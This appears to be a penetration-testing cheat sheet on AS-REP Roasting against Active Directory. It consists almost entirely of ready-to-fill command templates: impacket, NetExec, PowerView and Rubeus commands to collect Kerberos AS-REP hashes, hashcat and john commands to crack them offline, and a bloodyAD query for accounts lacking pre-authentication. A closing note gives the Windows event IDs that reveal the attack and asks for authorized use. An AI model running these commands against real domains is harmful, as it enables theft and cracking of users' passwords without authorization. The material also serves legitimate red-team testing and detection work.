# AS-REP Roasting

Accounts with `DONT_REQ_PREAUTH` return a crackable AS-REP response without a password.

## Linux

```bash
impacket-GetNPUsers '<DOMAIN>/' -usersfile <USERS_FILE> \
  -dc-ip <DC_IP> -no-pass -format hashcat -outputfile <ASREP_OUTPUT>
```

```bash
nxc ldap <DC_IP> -u <USERS_FILE> -p '' --asreproast <ASREP_OUTPUT>
```

## Windows

```powershell
# PowerView & AD Module enumeration
Get-DomainUser -PreauthNotRequired | Select-Object SamAccountName, UserAccountControl
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true} -Properties DoesNotRequirePreAuth |
  Select-Object SamAccountName, DoesNotRequirePreAuth
```

```powershell
# Rubeus — single user, all users, or authenticated enumeration
.\Rubeus.exe asreproast /user:<TARGET_USER> /format:hashcat /outfile:<ASREP_OUTPUT>
.\Rubeus.exe asreproast /format:hashcat /outfile:<ASREP_OUTPUT> /nowrap
.\Rubeus.exe asreproast /creduser:'<DOMAIN>\<USERNAME>' /credpassword:'<PASSWORD>' /format:hashcat /outfile:<ASREP_OUTPUT>
```

## Crack

```bash
hashcat -m 18200 <ASREP_OUTPUT> <WORDLIST> -r <RULE_FILE>
john --format=krb5asrep --wordlist=<WORDLIST> <ASREP_OUTPUT>
```

## Check the Flag

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get search --filter '(userAccountControl:1.2.840.113556.1.4.803:=4194304)' \
  --attr sAMAccountName
```

> **OPSEC / Detection:** AS-REP requests generate **Event ID `4768`** on the DC. Multiple `4768` events without prior **`4771`** (pre-authentication failure) for the same account indicate AS-REP Roasting.

Use the [BloodyAD](../ad/bloodyad.md) UAC operation only when authorized and only on an account you control.
